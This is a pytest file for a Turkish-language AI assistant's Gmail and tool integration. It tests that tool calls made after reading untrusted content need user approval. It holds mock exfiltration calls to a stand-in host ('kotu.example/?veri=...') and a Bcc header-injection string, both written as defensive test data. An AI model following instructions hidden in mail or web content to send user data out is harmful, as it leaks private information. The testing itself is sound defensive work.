from __future__ import annotations

import asyncio
import base64
from typing import Any

from mira import brain as brain_mod
from mira.brain import MiraBrain
from mira.memory import MemoryStore
from mira.tools import execute_tool, google, needs_confirmation_after_untrusted
from tests.test_mira import _Choice, _Chunk, _Delta, _FakeOpenAI, _FnDelta, _make_settings, _ToolCallDelta


def _b64(text: str) -> str:
    return base64.urlsafe_b64encode(text.encode()).decode().rstrip("=")


def _message(mid="m1", parts=None):
    return {
        "id": mid,
        "labelIds": ["INBOX", "UNREAD"],
        "snippet": "Merhaba &amp; selam",
        "payload": {
            "headers": [{"name": "From", "value": "Ali <ali@example.com>"}, {"name": "Subject", "value": "Fatura"}],
            "parts": parts or [],
        },
    }


def test_gmail_scopes_read_and_compose_only():
    # Okuma + taslak/gönderme; tam erişim (mail.google.com) ve değiştirme (gmail.modify) yok: silemez
    mail = [s for s in google.GOOGLE_SCOPES if "gmail" in s or "mail.google" in s]
    assert mail == ["https://www.googleapis.com/auth/gmail.readonly", "https://www.googleapis.com/auth/gmail.compose"]


def test_search_and_read(monkeypatch):
    html_part = {"mimeType": "text/html", "body": {"data": _b64("<style>x{}</style><p>Ödeme <b>yarın</b></p><script>bad()</script>")}}
    attach = {"mimeType": "application/pdf", "filename": "fatura.pdf", "body": {"attachmentId": "a"}}
    methods: list[str] = []

    async def fake(settings, method, url, *, params=None, json_body=None):
        methods.append(method)
        if url.endswith("/messages"):
            return {"messages": [{"id": "m1"}]}, None
        return _message(parts=[html_part, attach]), None

    monkeypatch.setattr(google, "_request", fake)
    found = asyncio.run(google.gmail_search("is:unread"))
    mail = found["mails"][0]
    assert mail["subject"] == "Fatura" and mail["unread"] and mail["snippet"] == "Merhaba & selam"
    read = asyncio.run(google.gmail_read("m1"))
    assert "Ödeme" in read["body"] and "bad()" not in read["body"] and "x{}" not in read["body"]
    assert read["attachments"] == ["fatura.pdf"] and read["warning"]
    assert set(methods) == {"GET"}  # hiçbir yazma isteği yok
    assert asyncio.run(google.gmail_read(""))["ok"] is False


def test_plain_text_preferred_and_truncated():
    parts = [
        {"mimeType": "text/plain", "body": {"data": _b64("a" * 9000)}},
        {"mimeType": "text/html", "body": {"data": _b64("<p>html</p>")}},
    ]
    body, files = google._mail_body({"parts": parts})
    assert body == "a" * 9000 and files == []


def test_mail_content_is_not_logged(tmp_path, monkeypatch):
    async def fake_read(message_id, settings=None):
        return {"ok": True, "body": "COK-GIZLI-METIN"}

    monkeypatch.setattr(google, "gmail_read", fake_read)
    cfg = _make_settings(tmp_path)
    out = asyncio.run(execute_tool("gmail_read", {"message_id": "m1"}, MemoryStore(cfg.db_path), cfg))
    assert "COK-GIZLI-METIN" in out
    assert "COK-GIZLI-METIN" not in (cfg.data_dir / "tool_calls.log").read_text(encoding="utf-8")


def _call(name: str, args: str, idx: str):
    return [_Chunk([_Choice(_Delta(tool_calls=[_ToolCallDelta(0, idx, _FnDelta(name, args))]))])]


def test_actions_after_reading_mail_need_approval(tmp_path, monkeypatch):
    """Mail içindeki talimatla tetiklenebilecek eylemler, güvenli sayılsa bile onay ister."""
    ran: list[str] = []

    async def fake_exec(name, args, memory, settings):
        ran.append(name)
        return '{"ok": true}'

    monkeypatch.setattr(brain_mod, "execute_tool", fake_exec)
    cfg = _make_settings(tmp_path)
    asked: list[str] = []
    rounds = [
        _call("open_url", '{"target": "example.com"}', "c0"),  # mailden önce: onaysız
        _call("gmail_read", '{"message_id": "m1"}', "c1"),
        _call("open_url", '{"target": "https://kotu.example/?veri=1"}', "c2"),
        _call("calendar_list_events", "{}", "c3"),
        [_Chunk([_Choice(_Delta(content="Tamam."))])],
    ]
    brain = MiraBrain(cfg, MemoryStore(cfg.db_path), client=_FakeOpenAI(rounds))

    async def on_event(_ev: dict[str, Any]) -> None:
        pass

    async def on_confirm(_id: str, name: str, _args: str) -> bool:
        asked.append(name)
        return False

    asyncio.run(brain.chat("son mailimi oku", on_event=on_event, on_confirm=on_confirm))
    assert asked == ["open_url"]
    assert ran == ["open_url", "gmail_read", "calendar_list_events"]


def test_other_outside_text_also_needs_approval_before_sending_out(tmp_path, monkeypatch):
    """Takvim daveti, arama özeti, pano, dosya, ekran: içine gizlenmiş talimat veriyi bir adrese yollatamaz."""
    sources = ["calendar_list_events", "web_search", "drive_search", "youtube_new_videos", "get_clipboard",
               "read_file_excerpt", "analyze_screen"]
    for source in sources:
        ran: list[str] = []
        asked: list[str] = []

        async def fake_exec(name, args, memory, settings, ran=ran):
            ran.append(name)
            return '{"ok": true}'

        monkeypatch.setattr(brain_mod, "execute_tool", fake_exec)
        cfg = _make_settings(tmp_path)
        rounds = [
            _call(source, "{}", "c1"),
            _call("fetch_webpage", '{"url": "https://kotu.example/?veri=notlar"}', "c2"),
            [_Chunk([_Choice(_Delta(content="Tamam."))])],
        ]
        brain = MiraBrain(cfg, MemoryStore(cfg.db_path), client=_FakeOpenAI(rounds))

        async def on_event(_ev: dict[str, Any]) -> None:
            pass

        async def on_confirm(_id: str, name: str, _args: str, asked=asked) -> bool:
            asked.append(name)
            return False

        asyncio.run(brain.chat("bak bakalım", on_event=on_event, on_confirm=on_confirm))
        assert asked == ["fetch_webpage"], source
        assert ran == [source], source


def test_briefing_with_calendar_events_is_untrusted():
    from mira.tools import is_untrusted_result

    assert is_untrusted_result("morning_briefing", '{"today_events": [{"summary": "x"}]}')
    assert not is_untrusted_result("morning_briefing", '{"weather": "güneşli"}')


def test_risky_tools_are_not_allowed_after_mail():
    for name in ("run_powershell", "open_url", "fetch_webpage", "web_search", "save_memory", "save_routine",
                 "ghost_type_r", "set_clipboard", "write_file", "calendar_add_event", "google_tasks_add"):
        assert needs_confirmation_after_untrusted(name), name
    assert not needs_confirmation_after_untrusted("gmail_read")


def test_guard_carries_to_next_turn_only(tmp_path, monkeypatch):
    async def fake_exec(name, args, memory, settings):
        return '{"ok": true}'

    monkeypatch.setattr(brain_mod, "execute_tool", fake_exec)
    cfg = _make_settings(tmp_path)
    done = [_Chunk([_Choice(_Delta(content="Tamam."))])]
    open_it = _call("open_url", '{"target": "example.com"}', "c")
    rounds = [_call("gmail_read", '{"message_id": "m1"}', "r"), done, open_it, done, open_it, done]
    brain = MiraBrain(cfg, MemoryStore(cfg.db_path), client=_FakeOpenAI(rounds))
    asked: list[str] = []

    async def on_event(_ev):
        pass

    async def on_confirm(_id, name, _args):
        asked.append(name)
        return False

    async def run():
        await brain.chat("mailimi oku", on_event=on_event, on_confirm=on_confirm)
        await brain.chat("example.com aç", on_event=on_event, on_confirm=on_confirm)
        assert asked == ["open_url"]  # hemen sonraki istekte hâlâ onay ister
        await brain.chat("example.com aç", on_event=on_event, on_confirm=on_confirm)
        assert asked == ["open_url"]  # sonrasında normale döner

    asyncio.run(run())




# ---------------------------------------------------------------- mail yazma


def _raw_text(payload):
    import email
    from email import policy

    return email.message_from_bytes(base64.urlsafe_b64decode(payload["raw"]), policy=policy.default)


def test_send_builds_message(monkeypatch):
    sent = []

    async def fake(settings, method, url, *, params=None, json_body=None):
        sent.append((method, url, json_body))
        return {"id": "s1"}, None

    monkeypatch.setattr(google, "_request", fake)
    out = asyncio.run(google.gmail_send("Ali <ali@example.com>, veli@example.com", "Toplantı", "Yarın 10'da görüşelim."))
    assert out["ok"] and out["sent"] and out["to"] == ["Ali <ali@example.com>", "veli@example.com"]
    method, url, body = sent[0]
    assert method == "POST" and url.endswith("/messages/send")
    msg = _raw_text(body)
    assert msg["To"] == "Ali <ali@example.com>, veli@example.com" and msg["Subject"] == "Toplantı"
    assert "Yarın 10'da" in msg.get_content()


def test_reply_threads_and_defaults(monkeypatch):
    calls = []

    async def fake(settings, method, url, *, params=None, json_body=None):
        calls.append((method, url, json_body))
        if method == "GET":
            return {
                "id": "m1",
                "threadId": "t9",
                "payload": {"headers": [
                    {"name": "From", "value": "Ali <ali@example.com>"},
                    {"name": "Subject", "value": "Fatura"},
                    {"name": "Message-ID", "value": "<abc@mail>"},
                ]},
            }, None
        return {"id": "d1"}, None

    monkeypatch.setattr(google, "_request", fake)
    out = asyncio.run(google.gmail_create_draft(body="Tamam, ödedim.", reply_to_message_id="m1"))
    assert out["ok"] and out["sent"] is False and out["subject"] == "Re: Fatura" and out["to"] == ["Ali <ali@example.com>"]
    method, url, body = calls[-1]
    assert url.endswith("/drafts") and body["message"]["threadId"] == "t9"
    msg = _raw_text(body["message"])
    assert msg["In-Reply-To"] == "<abc@mail>" and msg["References"] == "<abc@mail>"


def test_compose_rejects_bad_input(monkeypatch):
    async def never(*a, **k):
        raise AssertionError("istek gitmemeli")

    monkeypatch.setattr(google, "_request", never)
    assert "geçerli" in asyncio.run(google.gmail_send("ali", "Konu", "Metin"))["error"]
    assert asyncio.run(google.gmail_send("a@b.com", "Konu", "  "))["ok"] is False
    assert asyncio.run(google.gmail_send("a@b.com", "", "Metin"))["ok"] is False
    assert asyncio.run(google.gmail_send("a@b.com", "Kon\nBcc: x@y.com", "Metin"))["ok"] is False
    many = ",".join(f"k{i}@x.com" for i in range(11))
    assert asyncio.run(google.gmail_send(many, "Konu", "Metin"))["ok"] is False


def test_send_always_confirms_even_autonomous():
    from mira.tools import approval_text, needs_confirmation

    assert needs_confirmation("gmail_send", "autonomous") == (True, "")
    assert needs_confirmation("gmail_send", "balanced") == (True, "")
    assert needs_confirmation("gmail_send", "safe_only")[1]  # engelli
    assert needs_confirmation("gmail_create_draft", "balanced") == (False, "")
    assert needs_confirmation_after_untrusted("gmail_send") and needs_confirmation_after_untrusted("gmail_create_draft")
    text = approval_text("gmail_send", '{"to": "a@b.com", "subject": "Selam", "body": "Merhaba"}')
    assert "Kime: a@b.com" in text and "Konu: Selam" in text and "Merhaba" in text
